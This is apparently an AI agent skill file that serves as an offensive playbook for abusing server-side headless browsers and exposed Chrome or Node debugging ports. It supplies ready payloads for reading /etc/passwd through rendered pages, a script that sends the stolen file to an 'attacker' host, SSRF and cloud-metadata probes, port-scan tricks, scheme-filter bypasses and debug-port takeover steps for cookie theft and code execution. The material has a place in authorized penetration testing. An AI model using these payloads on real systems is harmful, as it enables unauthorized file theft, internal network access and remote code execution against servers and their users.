---
name: headless-browser
description: "Headless browser abuse. Use when a server renders attacker-controlled URLs/HTML (PDF/screenshot/preview bots) or exposes a Chrome/Node remote-debugging port."
metadata:
  user-invocable: "true"
---

# Headless Browser

## Shortcut
If a server-side headless browser renders your URL/HTML (PDF/screenshot/link-preview), try local file read via `file://`/iframe redirect, and SSRF/port-scan to internal services. If a remote-debugging port (Chrome 9222, Node `--inspect` 9229) is reachable, connect to the DevTools WebSocket for cookies, LFI, and RCE.

## Detection
- Submit a page with `<iframe src="file:///etc/passwd">` or `window.location="file:///etc/passwd"`; check the rendered PDF/screenshot.
- Point the bot at `http://169.254.169.254/` or your Collaborator to confirm server-side fetch (SSRF).
- Expose check: `curl http://target:9222/json/version` returns a `webSocketDebuggerUrl` -> open debug port.
- False positives: client-side-only rendering (your own browser) isn't server-side; confirm the request originates from the target's IP.

## Payloads
Local file read via rendered page:
```html
<iframe src="file:///etc/passwd" width=800 height=800></iframe>
<script>window.location="file:///etc/passwd"</script>
```
Exfil when `--allow-file-access`/`--disable-web-security`:
```html
<script>fetch("file:///etc/passwd").then(r=>r.text()).then(f=>fetch("//attacker/?d="+btoa(f)))</script>
```
Remote debugging takeover:
```
curl http://target:9222/json/version          # grab webSocketDebuggerUrl
# connect to ws:// -> run Runtime.evaluate, read cookies, Page.navigate to file://
node --inspect=0.0.0.0:9229 app.js            # exposed inspector = RCE
```

## Bypasses
- Blocked schemes: try `file:`, `jar:`, `view-source:`, redirect chains, or an HTTP page that itself iframes `file://`.
- SSRF port scan: inject `<img src=http://127.0.0.1:PORT>` and time onerror.
- Chrome 136+ needs `--remote-allow-origins=*` and `--user-data-dir` for debug — but misconfigs still appear.

## Escalation & Impact
- LFI of server files (secrets, source), SSRF to cloud metadata/internal apps, and via the debug port: cookie theft, arbitrary file read, and RCE (Node inspector).
- Demonstrate with one internal/secret read or a cookie dump from the debug port.

## Tools
- [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) (debug-port cookies/tabs), Collaborator/interactsh, `chrome://inspect`.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Headless%20Browser
- https://book.hacktricks.xyz/linux-hardening/privilege-escalation/electron-cef-chromium-debugger-abuse
